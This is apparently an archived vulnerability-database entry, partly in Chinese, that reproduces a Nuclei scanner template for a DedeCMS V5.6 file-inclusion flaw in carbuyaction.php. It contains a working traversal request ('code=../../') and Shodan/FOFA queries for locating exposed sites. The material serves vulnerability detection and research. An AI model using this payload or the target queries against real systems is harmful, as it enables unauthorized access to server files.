---
title: 'dedecms-carbuyaction-fileinclude: DedeCmsV5.6 Carbuyaction Fileinclude'
cve: ''
severity: 高危
type: ''
vendor: dedecms
product: DedeCms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dedecms/dedecms-carbuyaction-fileinclude.yaml
biupoc_url: https://poc.biu.life/ti/KK1xzS5WBZna2LfoE7vomkSHBePMzj9S4P6mpoXSJRykhwAh2Uc60LS2E4qpSosgRL0bb9-hyNxE4tzfe3ESUMXdkD_hfeyVcPgppg
references:
- https://www.cnblogs.com/milantgh/p/3615986.html
- https://pentest-tools.com/vulnerabilities-exploits/dedecmsv56-carbuyaction-fileinclude_25632
- https://vulners.com/seebug/SSV:89106
- https://www.cnblogs.com/milantgh/p/3615863.html
- https://cn-sec.com/archives/320010.html
- https://lcx.cc/post/222/
- https://blog.51cto.com/u_15127558/4801509
- https://anyun.org/a/wangluoanquan/2016/0830/6201.html
---

# dedecms-carbuyaction-fileinclude: DedeCmsV5.6 Carbuyaction Fileinclude

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KK1xzS5WBZna2LfoE7vomkSHBePMzj9S4P6mpoXSJRykhwAh2Uc60LS2E4qpSosgRL0bb9-hyNxE4tzfe3ESUMXdkD_hfeyVcPgppg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DedeCms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A vulnerability in DedeCMS's 'carbuyaction.php' endpoint allows remote attackers to return the content of locally stored files via a vulnerability in the 'code' parameter.shodan: http.html:"power by dedecms" || title:"dedecms"fofa: app="DedeCMS"

## PoC

```yaml
id: dedecms-carbuyaction-fileinclude

info:
  name: DedeCmsV5.6 Carbuyaction Fileinclude
  author: pikpikcu
  severity: high
  description: A vulnerability in DedeCMS's 'carbuyaction.php' endpoint allows remote attackers to return the content of locally stored files via a vulnerability in the 'code' parameter.
  reference:
    - https://www.cnblogs.com/milantgh/p/3615986.html
  classification:
    cpe: cpe:2.3:a:dedecms:dedecms:*:*:*:*:*:*:*:*
    cwe-id: CWE-23,CWE-73
  metadata:
    verified: true
    max-request: 1
    vendor: dedecms
    product: dedecms
    shodan-query: http.html:"power by dedecms" || title:"dedecms"
  tags: dedecms,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/plus/carbuyaction.php?dopost=return&code=../../'

    headers:
      Cookie: code=cod
    host-redirects: true

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Cod::respond()"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100f4391f792d11ce2639c76f7c37bb49cac6987142d3a60a61eee0aab7d0874c2c022100ad5be27faf4ac8fc8df4bc02258daf659b86ec81720200f4094cd66fdcf84e64:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dedecms-carbuyaction-fileinclude-dedecmsv5-6-carbuyaction-fileinclude.yaml`](../../pocs/2025/2025_dedecms-carbuyaction-fileinclude-dedecmsv5-6-carbuyaction-fileinclude.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dedecms/dedecms-carbuyaction-fileinclude.yaml
- https://www.cnblogs.com/milantgh/p/3615986.html
- https://pentest-tools.com/vulnerabilities-exploits/dedecmsv56-carbuyaction-fileinclude_25632
- https://vulners.com/seebug/SSV:89106
- https://www.cnblogs.com/milantgh/p/3615863.html
- https://cn-sec.com/archives/320010.html
- https://lcx.cc/post/222/
- https://blog.51cto.com/u_15127558/4801509
- https://anyun.org/a/wangluoanquan/2016/0830/6201.html
